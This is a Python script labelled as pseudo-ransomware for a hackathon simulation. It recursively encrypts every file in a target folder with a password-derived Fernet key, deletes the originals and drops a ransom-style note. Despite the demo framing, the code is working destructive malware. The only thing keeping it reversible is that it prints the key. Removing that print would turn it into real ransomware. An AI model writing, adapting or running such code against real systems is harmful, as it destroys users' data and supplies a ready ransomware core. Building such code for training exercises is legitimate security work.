
# Usage: python pseudo_ransomware.py <target_folder> <password>
# Example: python pseudo_ransomware.py "C:\Users\Public\Documents" "MySecretPass2025"

import sys
import pathlib
from cryptography.fernet import Fernet
import base64
import hashlib

def derive_key(password: str) -> bytes:
    return base64.urlsafe_b64encode(hashlib.sha256(password.encode()).digest())

if len(sys.argv) != 3:
    print("[!] Usage: python pseudo_ransomware.py <target_folder> <password>")
    sys.exit(1)

TARGET_FOLDER = pathlib.Path(sys.argv[1])
PASSWORD = sys.argv[2]

if not TARGET_FOLDER.exists():
    print(f"[!] Folder not found: {TARGET_FOLDER}")
    sys.exit(1)

key = derive_key(PASSWORD)
cipher = Fernet(key)

print("=== PSEUDO-RANSOMWARE STARTED ===")
print(f"Target folder : {TARGET_FOLDER.resolve()}")
print(f"Password      : {PASSWORD}")
print(f"Encryption key: {key.decode()} (base64)")

encrypted_count = 0
NOTE_CONTENT = f"""
!!! HACKATHON SIMULATION - YOUR FILES ARE ENCRYPTED !!!
Folder: {TARGET_FOLDER}
To decrypt, run:
    python decryptor.py \"{TARGET_FOLDER}\" \"{PASSWORD}\"
This is only a demo — no real harm done.
"""

for file_path in TARGET_FOLDER.rglob("*"):
    if file_path.is_file() and file_path.suffix != ".encrypted" and file_path.name != "YOU_HAVE_BEEN_SIMULATED.txt":
        try:
            data = file_path.read_bytes()
            encrypted = cipher.encrypt(data)
            encrypted_path = file_path.with_suffix(file_path.suffix + ".encrypted")
            encrypted_path.write_bytes(encrypted)
            file_path.unlink()
            print(f"[+] Encrypted: {file_path.name} → {encrypted_path.name}")
            encrypted_count += 1
        except Exception as e:
            print(f"[-] Failed {file_path}: {e}")


note_path = TARGET_FOLDER / "YOU_HAVE_BEEN_SIMULATED.txt"
note_path.write_text(NOTE_CONTENT, encoding="utf-8")
print(f"[+] Ransom note dropped: {note_path.name}")
print(f"\n=== SIMULATION COMPLETE - {encrypted_count} files encrypted ===\n")
